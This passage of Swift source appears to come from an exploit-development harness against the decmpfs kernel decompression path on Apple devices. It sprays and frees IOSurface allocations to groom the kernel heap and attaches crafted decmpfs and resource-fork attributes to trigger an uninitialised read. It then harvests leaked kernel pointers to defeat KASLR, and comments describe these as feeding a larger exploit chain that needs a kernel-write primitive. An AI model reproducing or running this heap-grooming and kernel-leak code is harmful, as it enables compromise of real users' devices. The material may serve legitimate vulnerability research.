    //   nofill — surfaces allocated and freed untouched. Foreign bytes in the slot
    //            are prior kernel content (pointer shape = the KASLR step).
    // Read-only: every value is classified, never dereferenced.

    static func groomSurfaceSweep(times: Int, fill: Bool) -> [String] {
        let log = Log()
        let n = min(max(times, 1), 20)
        log.append("=== decmpfs groom-isurf start (x\(n), fill=\(fill)) ===")
        guard let v = loadVectors().first(where: { $0.name == "chunked-produce0-one" }) else {
            log.append("isurf: chunked-produce0-one vector missing — push vectors first [O]")
            return log.lines
        }
        let readsDir = FileManager.default
            .urls(for: .documentDirectory, in: .userDomainMask)[0]
            .appendingPathComponent("decmpfs_reads")
        try? FileManager.default.createDirectory(at: readsDir, withIntermediateDirectories: true)
        let tmp = FileManager.default.temporaryDirectory

        for run in 1...n {
            let marker = UInt8(0xA0 &+ UInt8(run & 0x1F))

            // 1) spray IOSurface backing stores across the 16/32/64/128 KiB
            //    neighbourhood of the slot, so the freed pages sit in the pool.
            var surfaces: [IOSurfaceRef] = []
            let sizes = [0x4000, 0x8000, 0x10000, 0x20000]
            for i in 0..<48 {
                let bytes = sizes[i % sizes.count]
                let props: [String: Any] = [
                    kIOSurfaceWidth as String: max(bytes / 4, 1),
                    kIOSurfaceHeight as String: 1,
                    kIOSurfaceBytesPerElement as String: 4,
                    kIOSurfacePixelFormat as String: 0x42475241, // 'BGRA'
                ]
                guard let s = IOSurfaceCreate(props as CFDictionary) else { continue }
                if fill, IOSurfaceLock(s, [], nil) == KERN_SUCCESS {
                    let base = IOSurfaceGetBaseAddress(s)
                    let sz = IOSurfaceGetAllocSize(s)
                    if sz > 0 { memset(base, Int32(marker), sz) }
                    _ = IOSurfaceUnlock(s, [], nil)
                }
                surfaces.append(s)
            }
            let sprayed = surfaces.count
            // 2) free them — backing stores + kernel objects return to the pool.
            //    IOSurfaceRef is a CF object with ARC-managed retain; dropping the
            //    last strong reference here releases it synchronously.
            surfaces.removeAll()

            // 3) trigger the produce=0 read
            let p = tmp.appendingPathComponent("isurf_trigger").path
            try? FileManager.default.removeItem(atPath: p)
            _ = FileManager.default.createFile(atPath: p, contents: v.original)
            var attachOk = true
            if !v.rfork.isEmpty, setXattr(p, name: rfName, value: v.rfork) != 0 { attachOk = false }
            if attachOk, setXattr(p, name: xattrName, value: v.decmpfs) != 0 { attachOk = false }
            if attachOk {
                let fh = FileHandle(forWritingAtPath: p)
                try? fh?.truncate(atOffset: 0)
                try? fh?.close()
                attachOk = chflags(p, UInt32(UF_COMPRESSED)) == 0
            }
            guard attachOk else {
                log.append("i r\(run): trigger attach failed [O]")
                try? FileManager.default.removeItem(atPath: p)
                continue
            }
            let got = (try? Data(contentsOf: URL(fileURLWithPath: p))) ?? Data()
            try? got.write(to: readsDir.appendingPathComponent("isurf_r\(run).bin"))

            var buckets: [String: Int] = [:]
            var ptrs: [String] = []
            var markerHits = 0
            let slot0 = min(got.count, 0x10000)
            if got.count >= 8 {
                for off in stride(from: 0, to: got.count - 7, by: 8) {
                    let val = got.withUnsafeBytes {
                        $0.loadUnaligned(fromByteOffset: off, as: UInt64.self)
                    }
                    let b = classify(val)
                    buckets[b, default: 0] += 1
                    if b.hasPrefix("kernel") && ptrs.count < 12 {
                        ptrs.append(String(format: "+0x%04x=0x%016llx", off, val))
                    }
                }
                var off = 0
                while off + 8 <= slot0 {
                    if got[off..<(off + 8)].allSatisfy({ $0 == marker }) {
                        markerHits += 1; off += 8
                    } else { off += 1 }
                }
            }
            let desc = buckets.sorted { $0.key < $1.key }
                .map { "\($0.key)=\($0.value)" }.joined(separator: " ")
            let ps = ptrs.isEmpty ? "" : "  PTR: " + ptrs.joined(separator: " ")
            log.append("i r\(run): sprayed=\(sprayed) marker=0x\(String(marker, radix: 16)) "
                + "marker_hits=\(markerHits) read=\(got.count)B \(desc)\(ps)")

            try? FileManager.default.removeItem(atPath: p)
        }
        log.append("=== decmpfs groom-isurf end ===")
        return log.lines
    }

    // MARK: the sweep

    /// Parse the journal for the latest kernel-range qwords (chain S2b export).
    static func leakSummaryFromJournal() -> String {
        let path = Log().fileURL.path
        guard let raw = try? String(contentsOfFile: path, encoding: .utf8) else {
            return "decmpfs leak-summary: no journal at \(path)\n"
        }
        var lines = raw.split(separator: "\n").map(String.init)
        lines.reverse()
        var picked: [String] = []
        for ln in lines {
            if ln.contains("+0x") && ln.contains("0xfffffff") {
                picked.append(ln.trimmingCharacters(in: .whitespaces))
            }
            if picked.count >= 12 { break }
        }
        if picked.isEmpty {
            return "decmpfs leak-summary: no kernel-range lines in journal (run decmpfs repeat first)\n"
        }
        var out = "decmpfs leak-summary: latest kernel-classified qwords [O]\n"
        for p in picked.reversed() { out += "  \(p)\n" }
        out += "decmpfs leak-summary: for chain S2b → S5 (needs kernel write partner)\n"
        return out
    }

    @discardableResult
    static func sweep() -> [String] {
        let log = Log()
        log.append("=== decmpfs sweep start (\(Date())) ===")

        let vectors = loadVectors()
        guard !vectors.isEmpty else {
            log.append("no vectors in Documents/decmpfs_vectors — push blobs from host first")
            return log.lines
        }
        log.append("loaded \(vectors.count) vector(s) [O]")
        guard stepZeroGate(log) else { return log.lines }

        let tmp = FileManager.default.temporaryDirectory
        for v in vectors {
            // hostile configs only run after the gate; controls always run
            if !v.baselineValid { log.append("--- \(v.name): \(v.note) [hostile]") }
            else { log.append("--- \(v.name): \(v.note) [control]") }

            let p = tmp.appendingPathComponent("decmp_\(v.name)").path
            try? FileManager.default.removeItem(atPath: p)
            guard FileManager.default.createFile(atPath: p, contents: v.original) else {
                log.append("  create failed — skipped [O]")
                continue
            }
            if !v.rfork.isEmpty {
                let r = setXattr(p, name: rfName, value: v.rfork)
                log.append("  setxattr rfork(\(v.rfork.count)B) -> \(r == 0 ? "ok" : "errno \(r)") [O]")
                if r != 0 { try? FileManager.default.removeItem(atPath: p); continue }
            }
            let r2 = setXattr(p, name: xattrName, value: v.decmpfs)
            log.append("  setxattr decmpfs(\(v.decmpfs.count)B) -> \(r2 == 0 ? "ok" : "errno \(r2)") [O]")
            if r2 != 0 { try? FileManager.default.removeItem(atPath: p); continue }

            // validated activation recipe: truncate payload to 0, then flag
            // UF_COMPRESSED so the kernel engages transparent decompression
            let fh = FileHandle(forWritingAtPath: p)
            try? fh?.truncate(atOffset: 0)
            try? fh?.close()
            let cf = chflags(p, UInt32(UF_COMPRESSED))
            log.append("  truncate(0) -> ok, chflags(UF_COMPRESSED) -> \(cf == 0 ? "ok" : "errno \(errno)") [O]")
            if cf != 0 {
                log.append("  VERDICT: chflags failed — decompression will not engage [O]")
                try? FileManager.default.removeItem(atPath: p)
                continue
            }

            // read back through the kernel's transparent decompression
            let got = (try? Data(contentsOf: URL(fileURLWithPath: p))) ?? Data()
            let st = (try? FileManager.default.attributesOfItem(atPath: p))?[FileAttributeKey.size] as? Int ?? -1
            log.append("  stat size=\(st) readback=\(got.count)B expected=\(v.original.count)B [O]")
            if got == v.original {
                log.append("  VERDICT: kernel decompressed content exactly [O] — format accepted")
                classifyReadback(got, log: log)
            } else if got.isEmpty {
                log.append("  VERDICT: read-back empty — kernel did not engage decompression [O]")
            } else {
                log.append("  VERDICT: partial/other readback — analyzing [O]")
                classifyReadback(got, log: log)
            }
            try? FileManager.default.removeItem(atPath: p)
        }
        log.append("=== decmpfs sweep end ===")
        return log.lines
    }
}

// MARK: - Data hex helper

extension Data {
    init?(hexString: String) {
        let chars = Array(hexString.utf8)
        guard chars.count % 2 == 0 else { return nil }
        var bytes: [UInt8] = []
        bytes.reserveCapacity(chars.count / 2)
        func nib(_ c: UInt8) -> UInt8? {
            switch c {
            case 0x30...0x39: return c - 0x30
            case 0x61...0x66: return c - 0x61 + 10
            case 0x41...0x46: return c - 0x41 + 10
            default: return nil
            }
        }
        var i = 0
        while i < chars.count {
            guard let hi = nib(chars[i]), let lo = nib(chars[i + 1]) else { return nil }
            bytes.append(hi << 4 | lo)
            i += 2
        }
        self.init(bytes)
    }
}
